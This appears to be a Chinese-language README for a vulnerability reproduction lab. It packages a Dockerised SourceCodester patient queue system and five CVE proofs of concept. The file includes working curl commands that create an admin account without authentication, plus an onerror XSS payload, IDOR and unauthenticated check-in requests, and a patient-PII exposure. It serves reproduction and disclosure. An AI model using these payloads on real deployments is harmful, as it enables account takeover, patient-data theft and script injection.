# Patients Waiting Area Queue Management System 1.0（SourceCodester PQMS）—— 漏洞复现交付

本交付目录包含一个单容器复现镜像（Debian + Apache2 + PHP 8.2 + MariaDB 10.11，库 `db_pqms` 已按上游
`db/db_pqms.sql` 灌好数据）以及 5 条漏洞的 PoC / 抓包 / 复现报告：种子 CVE-2026-162947
（`pqms/php/api_register_staff.php` 员工注册接口缺认证，未授权创建 `role=admin` 员工账号），
以及由 NVD / CVE.org 关键词扩展得到的 4 条同产品候选（未授权挂号、未授权导出患者 PII、
checkin.php `patient_id` IDOR、`queue.php` 存储型 XSS）。

## 1. 交付物与获取方式

- 镜像 tar **不在本目录内**（外部目录交付，交付人提供的外部 tar 目录中，文件名形如 `pqms_1.0_*.tar`）。
  导入并自发现镜像名：

```bash
TAR=/path/to/pqms_1.0_w017.tar          # 交付人提供的外部 tar 路径
sha256sum "$TAR"                        # 与 MANIFEST.json 的 image.tar_sha256 对照
docker load -i "$TAR"
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep '^pqms:1.0$' | head -1)
docker image inspect --format '{{.Id}}' "$IMG"   # 应等于 MANIFEST.json 的 image.digest
```

- 校验和以 `MANIFEST.json` 的 `image.tar_sha256`（31e1723a…6467）/ `image.tar_bytes`（287274496）为准；
  不保留 `.tar.sha256` 伴生文件。
- 镜像 digest（`image.digest`）：`sha256:ef9c0def849fde6299fb676b46e568b8fb57d40e614451b35566fb637a58c0a1`
- 镜像大小：281,296,769 bytes（约 268 MiB）

## 2. 启动与端口

```bash
docker run -itdP --name pqms-lab "$IMG"
docker port pqms-lab 80/tcp             # -P 每次重新分配宿主端口，必须现查
PORT=$(docker port pqms-lab 80/tcp | head -1 | sed 's/.*://')
curl --noproxy '*' "http://127.0.0.1:${PORT}/pqms/"     # 应看到 "PQMS - Patient Queue Management System"
```

- 应用部署在 `/var/www/html/pqms/`（URL 前缀 `/pqms/`，与上游 README 的 `htdocs/pqms/`、公告路径
  `pqms/php/api_register_staff.php` 一致）。
- 入口脚本顺序：初始化 `/var/lib/mysql`（若空）→ 起 `mariadbd`（只监听 127.0.0.1 + unix socket）→
  轮询就绪 → 建库 `db_pqms` 并导入 `db/db_pqms.sql`（首次）→ 起 Apache 前台。
  首次启动约 5–10 秒内 Apache 才可用；`-p` 映射端口在这段时间会连接被重置，等 `/pqms/` 返回 200 再跑 PoC。
- 数据在容器可写层（未声明 VOLUME）：`docker rm -f pqms-lab` 后重建容器即回到初始数据库状态
  （`staff` 表 7 行、自增起点 867）。
- 清理：`docker rm -f pqms-lab`。

## 3. 默认凭据

- 上游示例数据（`db/db_pqms.sql`）里的初始员工：`admin@clinic.com`（admin 角色）、
  `mvumapatrick@gmail.com` / `1234554321`（doctor；口令来自上游 README 与 `php/migration.php`）。
- 数据库：库 `db_pqms`；应用 `php/db_connect.php` 写死 `root` / 空口令 / `localhost`（上游 XAMPP 默认）。
  镜像里把 `root@localhost` 配成 `unix_socket OR mysql_native_password` 且空口令以匹配应用源码，
  **应用源码未做任何修改**。
- 漏洞利用过程本身不需要任何凭据。

## 4. 一键验证

- 首页：`GET /pqms/` → 200，标题 `PQMS - Patient Queue Management System`；
  `GET /pqms/login.php` → 200，标题 `PQMS - Staff Portal`。
- 对照（应被拒绝）：
  - `curl --noproxy '*' -i "http://127.0.0.1:${PORT}/pqms/php/api_register_staff.php"` → `HTTP 401` `{"message":"Unauthorized"}`；
  - `curl --noproxy '*' -X POST -i "http://127.0.0.1:${PORT}/pqms/php/api_token_manager.php"` → `HTTP 401` `{"message":"Invalid Authorization header"}`。
- 触发（未认证注册 admin 账号）：

```bash
curl --noproxy '*' -s -X POST -H 'Content-Type: application/json' \
  -d '{"firstName":"W017","lastName":"EvilAdmin","email":"w017-demo@example.com","password":"Pqms-Lab-Passw0rd!","role":"admin"}' \
  "http://127.0.0.1:${PORT}/pqms/php/api_register_staff.php"
# => {"success":true,"staff_id":867}
curl --noproxy '*' -s -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'email=w017-demo@example.com' --data-urlencode 'password=Pqms-Lab-Passw0rd!' \
  "http://127.0.0.1:${PORT}/pqms/php/api_register_staff.php"
# => {"token":"eyJ...","code":201,"data":{"id":867,...,"role":"admin",...}}
```

- 每条漏洞的完整证据、对照表与重跑步骤见 `REPORT-CVE-2026-162947.md`。

## 5. 镜像瘦身审计摘要

- profile：`repro-rebuild`
- before_bytes：554,666,011 → after_bytes：281,296,769（-273,369,242，约 -49%）
- methods：`slim-base-image`（debian:bookworm-slim）、`no-install-recommends`、`same-layer-apt-cleanup`、
  `mariadb-server-core`（只装 `mariadb-server-core` + `mariadb-client-core`，不再装完整 `mariadb-server`）、
  `drop-docs-man-locale-info`
- 明细见 `MANIFEST.json` 的 `image.slimming`；瘦身后已重新跑 `verify-image.sh` 与 `repro-verify.sh`，
  `verified_digest` 绑定到最终 digest。

## 6. 已知现象

- 应用 `php/db_connect.php` 每次请求都会 `include_once migration.php`：`CREATE TABLE IF NOT EXISTS`
  + 按 email 判重的初始数据检查（幂等，不覆盖已有数据）。
- 该端点的 `GET` 分支要求 `Authorization: Peer<JWT>`（前端 `js/script.js` 用的前缀就是 `Peer`），
  未认证 GET 返回 401；`POST` 表单分支是登录（返回 JWT），`POST` JSON 分支（带 `role`）是注册——
  注册分支**没有任何认证检查**，这就是本漏洞。
- 每次跑 PoC 会在 `staff` 表新增一行（email 带本次 nonce，形如 `w017-RV-xxxx@example.com`），
  连续多次运行后可超过 `admin.php` 的 `SELECT * FROM staff LIMIT 8` 显示上限——属预期行为。
- 角色枚举 `staff.role` 只接受 `admin|doctor|nurse|receptionist`；提交其它值会 MySQL 报错（不在本报告范围）。
- 容器内 Apache 启动时有一条 `AH00558: Could not reliably determine the server's fully qualified domain name`
  警告（无害，上游容器同样会出现）。
- 页面引用外网 CDN（bootstrap/jquery），离线环境下界面样式会缺失，但不影响 PHP API 行为。

## 7. 安全声明

- **默认口令弱（数据库 root 空口令、示例账号口令公开），且注册接口无需认证即可建管理员账号；
  仅供隔离实验环境使用。**
- `docker run -P` 会把容器端口发布到宿主**所有接口**。
- **严禁把本镜像/容器暴露到公网或任何不可信网络**；请只在本地/隔离网段验证，用完 `docker rm -f`。

## 8. 复现状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-162947 | PASS | 83 | evidence/CVE-2026-162947.pcap | poc/cve-2026-162947.py | REPORT-CVE-2026-162947.md | unauth POST /pqms/php/api_register_staff.php JSON role=admin -> HTTP 200 {"success":true,"staff_id":867}; login -> 201 JWT role='admin' id=867; JWT accepted (Authenticated user_id=867); controls: unauth POST api_token_manager 401, unauth GET register endpoint 401, pre-register login code 404, JSON without role 405, admin.php lists new account=True |
| CVE-2026-4617 | PASS | 51 | evidence/CVE-2026-4617.pcap | poc/cve-2026-4617.py | REPORT-CVE-2026-4617.md | unauth POST /pqms/php/api_patient_checkin.php type=walk-in (patientId=2, invalid Authorization header) -> HTTP 200 {"success": true, "quenumber": "WALK-11"}; queue.php shows WALK-11 for 'James Kamanga'; ValidateToken() defined (line 220) but never called - no auth on any handler; controls: unauth POST api_token_manager 401, no-type POST 405, missing patientId 400 |
| CVE-2026-3817 | PASS | 22 | evidence/CVE-2026-3817.pcap | poc/cve-2026-3817.py | REPORT-CVE-2026-3817.md | unauth GET /pqms/patient-search.php -> HTTP 200 without any cookie/Authorization; HTML embeds const Patients = [11 records] with id/first_name/last_name/dob/phone (e.g. Harry Maguire, dob 2006-06-14, phone 0999107724); no auth check in file; control: unauth POST api_token_manager -> 401 |
| CVE-2026-3724 | PASS | 75 | evidence/CVE-2026-3724.pcap | poc/cve-2026-3724.py | REPORT-CVE-2026-3724.md | unauth GET /pqms/checkin.php?patient_id=1 reflects hidden patientId=1 (own id=13); unauth POST /pqms/php/api_patient_checkin.php type=walk-in patientId=1 -> HTTP 200 {"success": true, "quenumber": "WALK-13"}; queue.php then lists WALK-13 under victim 'Harry Maguire' (patient_id=1) - queue submission on behalf of another patient with no ownership check (IDOR); controls: api_token_manager 401, missing patientId 400, own patient_id reflected normally |
| CVE-2026-3171 | PASS | 49 | evidence/CVE-2026-3171.pcap | poc/cve-2026-3171.py | REPORT-CVE-2026-3171.md | unauth POST api_register_patient.php firstName=<img src=x onerror=alert(1)> -> patient id 11; walk-in checkin -> WALK-8; GET /pqms/queue.php renders the raw <img src=x onerror=alert(1)> unescaped in the UPCOMING PATIENTS name div (HTML-escaped &lt;img form absent) -> stored XSS; controls: api_token_manager 401, baseline queue.php had no payload |

总计 5 条：PASS=5 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 9. 漏洞清单（索引）

| CVE | 简述 | 结论 | 报告 |
|---|---|---|---|
| CVE-2026-162947 | 种子：`pqms/php/api_register_staff.php` 缺认证，未授权注册 `role=admin` 员工账号 | PASS | `REPORT-CVE-2026-162947.md` |
| CVE-2026-4617 | 扩展：`pqms/php/api_patient_checkin.php` 的 `ValidateToken()` 从未被调用，未认证可 walk-in 挂号/建队列 | PASS | `REPORT-CVE-2026-4617.md` |
| CVE-2026-3817 | 扩展：`pqms/patient-search.php` 无鉴权，页面内嵌 `const Patients` 导出整表患者 PII（姓名/生日/电话） | PASS | `REPORT-CVE-2026-3817.md` |
| CVE-2026-3724 | 扩展：`pqms/checkin.php?patient_id=` 越权（IDOR）——替他人患者提交队列/挂号 | PASS | `REPORT-CVE-2026-3724.md` |
| CVE-2026-3171 | 扩展：`pqms/queue.php` 存储型 XSS —— 患者 firstname/lastname 原样渲染到公共候诊屏 | PASS | `REPORT-CVE-2026-3171.md` |

- 扩展检索候选文档：`docs/CVE-2026-162947-nvd-candidates.md`（通道 cveorg，命中 16、已选 5；
  其中 CVE-2026-162948 属本轮队列种子（另一 worker 的种子），本 worker 未认领/未复现，仅留在该文档正文）

- 证据索引：`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 交付契约：`MANIFEST.json`

## 10. 这个环境不展示什么（边界）

- 不展示真实生产部署（XAMPP/Windows 或 phpMyAdmin 安装流程）；本镜像是 Linux/PHP 8.2 + MariaDB 10.11 最小复现环境。
- 未展示硬编码 JWT 密钥问题（CVE-2026-162948，属本轮另一 worker 的种子，本交付未复现）以及
  `admin.php`/`dashboard.php` 服务端未做会话校验等其它问题。
- 未做修复版对照镜像：所有公告均未给出补丁，上游仓库无修复提交；对照只覆盖「同一应用里真正调用了
  ValidateToken 的接口对匿名请求返回 401」「触发前页面不含 XSS 载荷」「注册前账号不存在」等。
- 未在真实浏览器中执行 JS 验证 XSS 弹窗（只做服务端 HTML 未转义取证）。
- 未测各接口的 CSRF / 频控 / 邮件验证等加固项（源码中不存在这些机制）。
- 扩展检索：`nvd-search.sh` 不支持 `--exclude-ids-file`，已人工比对
  `known_cves.txt`（5 个候选均未在历史 PASS 列表）；检索通道为 `cveorg`（NVD 网页未解析出 CVE 链接，
  自动回退到 CVE.org，无降级候选）；共命中 16 条、按规则选前 5 条。
